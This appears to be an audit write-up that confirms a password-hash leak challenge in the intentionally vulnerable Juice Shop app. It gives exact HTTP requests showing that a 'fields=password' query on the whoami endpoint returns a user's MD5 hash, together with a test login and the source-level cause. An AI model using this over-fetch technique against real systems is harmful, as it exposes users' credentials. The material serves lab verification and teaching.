# H9 Audit — passwordHashLeakChallenge

**Hypothesis:** User password hash is leaked through an API response that should not include the password field.  
**Class:** `passwordHashLeakChallenge`  
**Location:** `GET /rest/user/whoami` (routes/currentUser.ts)  
**Auditor method:** Independent live reproduction (no verifier evidence consulted)  
**Result:** **audited-confirmed**

## Approach

Designed a reproduction from the claim alone: authenticate as a normal customer, call the whoami endpoint, and try to force the response to include a `password` field via query parameters (common field-selection / over-fetch pattern). Success criterion: HTTP response body contains a password hash for the authenticated user that is not part of the default public profile shape.

## Steps

1. Log in as `jim@juice-sh.op` / `ncc-1701` via `POST /rest/user/login` and capture the JWT from `authentication.token`.
2. Note that whoami authenticates via the `token` **cookie**, not the `Authorization` header (Bearer alone yields `{"user":{}}`).
3. Baseline: `GET /rest/user/whoami` with `Cookie: token=<JWT>` returns only standard fields:

```json
{"user":{"id":2,"email":"jim@juice-sh.op","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg"}}
```

4. Exploit: `GET /rest/user/whoami?fields=password` with the same cookie:

```http
GET /rest/user/whoami?fields=password HTTP/1.1
Host: localhost:3000
Cookie: token=<JWT>
```

Response:

```json
{"user":{"password":"e541ca7ecf72b8d1286474fc613e5e45"}}
```

5. Multi-field variant also works:

```http
GET /rest/user/whoami?fields=email,password,id
```

```json
{"user":{"email":"jim@juice-sh.op","password":"e541ca7ecf72b8d1286474fc613e5e45","id":2}}
```

6. Confirm the leaked value is the user's password hash: `md5("ncc-1701") == e541ca7ecf72b8d1286474fc613e5e45`.

## Independent source corroboration (after live hit)

`routes/currentUser.ts` builds the response from `req.query.fields` by copying arbitrary keys from `user.data` with no denylist for `password`. The challenge is marked solved when `response.user.password` is present. Default path (no `fields`) correctly omits password.

## Verdict

**Confirmed.** Authenticated whoami honors an unvalidated `fields` query parameter and will return the stored password hash when requested. This is a clear sensitive-data exposure on an endpoint that should never surface credential material.
